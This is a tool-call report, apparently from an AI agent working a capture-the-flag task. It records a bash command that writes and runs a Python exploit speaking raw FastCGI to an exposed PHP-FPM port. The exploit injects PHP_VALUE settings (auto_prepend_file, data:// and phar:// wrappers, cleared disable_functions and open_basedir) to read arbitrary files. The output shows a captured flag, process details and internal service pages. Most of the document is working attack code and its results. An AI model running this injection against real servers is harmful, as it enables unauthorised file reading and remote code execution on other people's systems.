# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-5
- **Identifier**: fcgi_prepend_flag_direct
- **Call ID**: 3JWgjvq9KdhoLUs2geXL9Eza5zZ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |-
    cat > /tmp/fcgi_v4.py << 'PYEOF'
    #!/usr/bin/env python3
    """PHP-FPM RCE via auto_prepend_file=/flag (plain text output as HTML)"""
    import socket, struct, time

    HOST = "172.18.0.2"
    PORT = 9000

    def encode_param(name, value):
        name = name.encode() if isinstance(name, str) else name
        value = value.encode() if isinstance(value, str) else value
        nl, vl = len(name), len(value)
        if nl < 256 and vl < 256:
            return struct.pack("!BB", nl, vl) + name + value
        return struct.pack("!II", nl | 0x80000000, vl | 0x80000000) + name + value

    def build_params(env):
        data = b""
        for k, v in env.items():
            data += fcgi_encode_param(k, v)
        data += b"\x00\x00\x00\x00"
        return data

    def fcgi_encode_param(name, value):
        name = name.encode() if isinstance(name, str) else name
        value = value.encode() if isinstance(value, str) else value
        nl, vl = len(name), len(value)
        if nl < 256 and vl < 256:
            return struct.pack("!BB", nl, vl) + name + value
        return struct.pack("!II", nl | 0x80000000, vl | 0x80000000) + name + value

    def fcgi_record(rec_type, req_id, content):
        length = len(content)
        padding = (8 - length % 8) % 8
        header = struct.pack("!BBHHBB", 1, rec_type, req_id, length, padding, 0)
        return header + content + b"\x00" * padding

    def recv_response(sock):
        stdout_data = b""
        stderr_data = b""
        while True:
            try:
                hdr = b""
                while len(hdr) < 8:
                    c = sock.recv(8 - len(hdr))
                    if not c:
                        return stdout_data, stderr_data
                    hdr += c
                rtype = hdr[1]
                clen = struct.unpack("!H", hdr[4:6])[0]
                padlen = hdr[6]
                body = b""
                to_read = clen + padlen
                while len(body) < to_read:
                    c = sock.recv(to_read - len(body))
                    if not c:
                        break
                    body += c
                actual = body[:clen]
                if rtype == 6:
                    stdout_data += actual
                elif rtype == 7:
                    stderr_data += actual
                elif rtype == 3:
                    break
            except:
                break
        return stdout_data, stderr_data

    def exploit(label, script_filename, php_value, stdin_data=b""):
        print(f"\n{'='*60}")
        print(f"[{label}]")
        print(f"  SCRIPT={script_filename}")
        print(f"  PHP_VALUE={php_value[:100]}")
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(6)
            s.connect((HOST, PORT))
        except Exception as e:
            print(f"  Connect failed: {e}")
            return None

        req_id = 1
        begin_body = struct.pack("!HB", 1, 0) + b"\x00" * 5

        env = {
            "GATEWAY_INTERFACE": "CGI/1.1",
            "SERVER_SOFTWARE": "nginx",
            "REMOTE_ADDR": "127.0.0.1",
            "SERVER_ADDR": "127.0.0.1",
            "SERVER_PORT": "80",
            "SERVER_NAME": "localhost",
            "SERVER_PROTOCOL": "HTTP/1.1",
            "REQUEST_METHOD": "GET",
            "QUERY_STRING": "",
            "DOCUMENT_ROOT": "/var/www/html",
            "SCRIPT_FILENAME": script_filename,
            "SCRIPT_NAME": "/index.php",
            "CONTENT_LENGTH": "",
            "CONTENT_TYPE": "",
        }
        if php_value:
            env["PHP_VALUE"] = php_value

        params_data = build_params(env)
        msg = fcgi_record(1, req_id, begin_body)
        msg += fcgi_record(4, req_id, params_data)
        msg += fcgi_record(4, req_id, b"")
        if stdin_data:
            msg += fcgi_record(5, req_id, stdin_data)
        msg += fcgi_record(5, req_id, b"")

        s.sendall(msg)
        time.sleep(1.5)
        stdout, stderr = recv_response(s)
        s.close()

        print(f"  STDOUT({len(stdout)}B):")
        text = stdout.decode("utf-8", errors="replace")
        print(text[:4000])
        if stderr:
            print(f"  STDERR: {stderr.decode('utf-8',errors='replace')[:1000]}")
        return text

    # === Attempt 1: auto_prepend_file=/flag (plain text will be output as HTML) ===
    exploit("prepend-/flag", "/var/www/html/index.php",
        "auto_prepend_file=/flag\ndisable_functions=none\nopen_basedir=")

    # === Attempt 2: auto_prepend_file=/flag.txt ===
    exploit("prepend-/flag.txt", "/var/www/html/index.php",
        "auto_prepend_file=/flag.txt\ndisable_functions=none\nopen_basedir=")

    # === Attempt 3: Try data:// without semicolon (use comma-only format) ===
    # PHP data:// format: data://text/plain,<content>
    # URL-encode PHP code to avoid special chars in ini value
    import urllib.parse, base64
    php_code = '<?php echo file_get_contents("/flag"); ?>'
    # Use URL-encoded form
    encoded = urllib.parse.quote(php_code)
    exploit("data-urlencoded", "/var/www/html/index.php",
        f"auto_prepend_file=data://text/plain,{encoded}\ndisable_functions=none\nopen_basedir=\nallow_url_include=On")

    # === Attempt 4: data:// with %3B instead of ; to avoid ini comment parsing ===
    b64 = base64.b64encode(b'<?php echo file_get_contents("/flag"); ?>').decode()
    exploit("data-base64-semicolon-encoded", "/var/www/html/index.php",
        f"auto_prepend_file=data://text/plain%3Bbase64,{b64}\ndisable_functions=none\nopen_basedir=\nallow_url_include=On")

    # === Attempt 5: Try /proc/self/fd/2 (stderr) or other fd tricks ===
    exploit("proc-self-fd-2", "/var/www/html/index.php",
        "auto_prepend_file=/proc/self/cmdline\ndisable_functions=none\nopen_basedir=")

    # === Attempt 6: phar:// on uploaded file ===
    exploit("phar-uploaded", "/var/www/html/index.php",
        "auto_prepend_file=phar:///tmp/e59394463109b67f326abec6230ee740.jpg\ndisable_functions=none\nopen_basedir=")

    # === Attempt 7: Try reading source of index.php on skumodel to understand the service ===
    # Use php://filter as auto_prepend_file - read=convert.base64-encode won't work with prepend
    # But if we just set prepend to read a .php file, its source would be parsed and executed
    # Let's try include_path tricks or direct read of source files
    print("\n\n=== Attempt 7: Read /var/www/html/ source files via prepend ===")
    for f in ["/var/www/html/sku_process.php", "/var/www/html/app.php", "/var/www/html/public/index.php"]:
        r = exploit(f"prepend-{f}", "/var/www/html/index.php",
            f"auto_prepend_file={f}\ndisable_functions=none\nopen_basedir=")
        if r and "flag" in r.lower():
            print(f"\n*** FOUND FLAG in {f}! ***")
            break

    PYEOF
    python3 /tmp/fcgi_v4.py 2>&1
shell: ""
timeout: 20
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 20 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_1587903201.sh
[info] Stdout(stream):

============================================================
[prepend-/flag]
  SCRIPT=/var/www/html/index.php
  PHP_VALUE=auto_prepend_file=/flag
disable_functions=none
open_basedir=
  STDOUT(339B):
X-Powered-By: PHP/7.4.33
Content-type: text/html; charset=UTF-8

<br />
<b>Warning</b>:  Unknown: failed to open stream: No such file or directory in <b>Unknown</b> on line <b>0</b><br />
<br />
<b>Fatal error</b>:  Unknown: Failed opening required '/flag' (include_path='.:/usr/local/lib/php') in <b>Unknown</b> on line <b>0</b><br />


============================================================
[prepend-/flag.txt]
  SCRIPT=/var/www/html/index.php
  PHP_VALUE=auto_prepend_file=/flag.txt
disable_functions=none
open_basedir=
  STDOUT(694B):
X-Powered-By: PHP/7.4.33
Content-type: text/html; charset=UTF-8

flag{736ec0da-d311-46ea-add6-605a4d1c1a9d}
SKU Model Service is running on port 4455. <br/><br/>Sku Service Remote Function - BETA Documentation.<br/><br/><strong>Transfer</strong> - Allow you to view transfer between SKU<br/><ul><li>http://127.0.0.1:4455/sku_transfer</li></ul><strong>Validate</strong> - Allow you to validate a SKU number<br/><ul><li>http://127.0.0.1:4455/sku_validation</li></ul><strong>Process</strong> - Allow you to upload and process an SKU number with a valid blob data<br/><li>Method: POST</li><li>Parameters:  data JPG file of the SKU number. </li><ul><li>http://127.0.0.1:4455/sku_process</li></ul>

============================================================
[data-urlencoded]
  SCRIPT=/var/www/html/index.php
  PHP_VALUE=auto_prepend_file=data://text/plain,%3C%3Fphp%20echo%20file_get_contents%28%22/flag%22%29%3B%20%3F%3
  STDOUT(0B):


============================================================
[data-base64-semicolon-encoded]
  SCRIPT=/var/www/html/index.php
  PHP_VALUE=auto_prepend_file=data://text/plain%3Bbase64,PD9waHAgZWNobyBmaWxlX2dldF9jb250ZW50cygiL2ZsYWciKTsgPz4
  STDOUT(0B):


============================================================
[proc-self-fd-2]
  SCRIPT=/var/www/html/index.php
  PHP_VALUE=auto_prepend_file=/proc/self/cmdline
disable_functions=none
open_basedir=
  STDOUT(669B):
X-Powered-By: PHP/7.4.33
Content-type: text/html; charset=UTF-8

php-fpm: pool www\x00SKU Model Service is running on port 4455. <br/><br/>Sku Service Remote Function - BETA Documentation.<br/><br/><strong>Transfer</strong> - Allow you to view transfer between SKU<br/><ul><li>http://127.0.0.1:4455/sku_transfer</li></ul><strong>Validate</strong> - Allow you to validate a SKU number<br/><ul><li>http://127.0.0.1:4455/sku_validation</li></ul><strong>Process</strong> - Allow you to upload and process an SKU number with a valid blob data<br/><li>Method: POST</li><li>Parameters:  data JPG file of the SKU number. </li><ul><li>http://127.0.0.1:4455/sku_process</li></ul>

============================================================
[phar-uploaded]
  SCRIPT=/var/www/html/index.php
  PHP_VALUE=auto_prepend_file=phar:///tmp/e59394463109b67f326abec6230ee740.jpg
disable_functions=none
open_based
  STDOUT(469B):
X-Powered-By: PHP/7.4.33
Content-type: text/html; charset=UTF-8

<br />
<b>Warning</b>:  Unknown: failed to open stream: internal corruption of phar &quot;/tmp/e59394463109b67f326abec6230ee740.jpg&quot; (__HALT_COMPILER(); not found) in <b>Unknown</b> on line <b>0</b><br />
<br />
<b>Fatal error</b>:  Unknown: Failed opening required 'phar:///tmp/e59394463109b67f326abec6230ee740.jpg' (include_path='.:/usr/local/lib/php') in <b>Unknown</b> on line <b>0</b><br />



=== Attempt 7: Read /var/www/html/ source files via prepend ===

============================================================
[prepend-/var/www/html/sku_process.php]
  SCRIPT=/var/www/html/index.php
  PHP_VALUE=auto_prepend_file=/var/www/html/sku_process.php
disable_functions=none
open_basedir=
  STDOUT(693B):
X-Powered-By: PHP/7.4.33
Content-Type: application/json

{"status":"failure","message":"No data received."}SKU Model Service is running on port 4455. <br/><br/>Sku Service Remote Function - BETA Documentation.<br/><br/><strong>Transfer</strong> - Allow you to view transfer between SKU<br/><ul><li>http://127.0.0.1:4455/sku_transfer</li></ul><strong>Validate</strong> - Allow you to validate a SKU number<br/><ul><li>http://127.0.0.1:4455/sku_validation</li></ul><strong>Process</strong> - Allow you to upload and process an SKU number with a valid blob data<br/><li>Method: POST</li><li>Parameters:  data JPG file of the SKU number. </li><ul><li>http://127.0.0.1:4455/sku_process</li></ul>

============================================================
[prepend-/var/www/html/app.php]
  SCRIPT=/var/www/html/index.php
  PHP_VALUE=auto_prepend_file=/var/www/html/app.php
disable_functions=none
open_basedir=
  STDOUT(355B):
X-Powered-By: PHP/7.4.33
Content-type: text/html; charset=UTF-8

<br />
<b>Warning</b>:  Unknown: failed to open stream: No such file or directory in <b>Unknown</b> on line <b>0</b><br />
<br />
<b>Fatal error</b>:  Unknown: Failed opening required '/var/www/html/app.php' (include_path='.:/usr/local/lib/php') in <b>Unknown</b> on line <b>0</b><br />


============================================================
[prepend-/var/www/html/public/index.php]
  SCRIPT=/var/www/html/index.php
  PHP_VALUE=auto_prepend_file=/var/www/html/public/index.php
disable_functions=none
open_basedir=
  STDOUT(364B):
X-Powered-By: PHP/7.4.33
Content-type: text/html; charset=UTF-8

<br />
<b>Warning</b>:  Unknown: failed to open stream: No such file or directory in <b>Unknown</b> on line <b>0</b><br />
<br />
<b>Fatal error</b>:  Unknown: Failed opening required '/var/www/html/public/index.php' (include_path='.:/usr/local/lib/php') in <b>Unknown</b> on line <b>0</b><br />


[info] Execution completed in 13s
``````````

## STDERR

(empty)
